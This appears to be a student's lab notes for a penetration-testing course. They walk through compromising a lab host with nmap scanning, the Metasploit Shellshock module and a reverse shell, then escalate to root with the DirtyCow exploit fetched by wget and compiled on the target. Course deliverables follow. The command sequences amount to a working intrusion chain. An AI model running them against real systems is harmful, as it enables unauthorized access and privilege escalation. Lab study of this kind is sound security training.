## Revisiting Cupcake
* Open 2 terminals
```
ping 10.0.5.23
sudo nmap -sS -vvv 10.0.5.23
sudo nmap -sC -sV 10.0.5.23 -p 22,80
curl http://10.0.5.23
curl http://10.0.5.23/cgi-bin/status
```
* Find apache version, use the right exploit for it https://www.exploit-db.com/exploits/34900
```
sudo msfconsole
use exploit/multi/http/apache_mod_cgi_bash_env_exec
show options
set RHOSTS 10.0.5.23
set TARGETURI /cgi-bin/status
show payloads
ip a
set LHOST wg0
set LPORT 443
exploit
background
sessions -i
sessions -i 1
getuid
shell
id
pwd
exit
```
![image](https://user-images.githubusercontent.com/90120192/205133949-9b5eb882-4829-4d14-8f07-95d71618cb32.png)

exit to Metasploit
```
python -c 'import pty; pty.spawn("/bin/bash")'
pwd
cat /etc/passwd
uname -a
```

Initiate DirtyCow
* in another tab:
```
wget https://raw.githubusercontent.com/Firefart/dirtycow/master/dirty.c
ls
```

Metasploit terminal:
```
upload /home/champuser/sec335/week11/dirty.c /tmp/dirty.c
shell
python -c 'import pty; pty.spawn("/bin/bash")'
cd /tmp
ls
gcc dirty.c -o exploit -lcrypt -lpthread
ls
chmod +x exploit
./exploit
^c, y LEFT OFF HERE
shell
python -c 'import pty; pty.spawn("/bin/bash")'
su firefart
id
cd /root
ls
cat root-flag.txt
ls /home
```

### Deliverable 1.  A screenshot showing your session information from your foothold session and optionally, a screenshot showing your root shell.

***
## Another Target

### Deliverable 2.  Gain a foothold on Nancurinir using Metasploit.  Provide a short video or series of screenshots that document your interactions with the target via your Metasploit session(s).  

Alternatively you can use metasploit on a home target such as [metasploitable2](https://docs.rapid7.com/metasploit/metasploitable-2/) or hackthebox target for this second target.  

### Deliverable 3.  Document Metasploit usage to include Exploit selection, Payload selection and the other SET instructions required to get your exploits and metasploit sessions to work.  Reflect on this activity and compare the relative merits of exploiting with the frameworks as compared to your hand crafted exploits.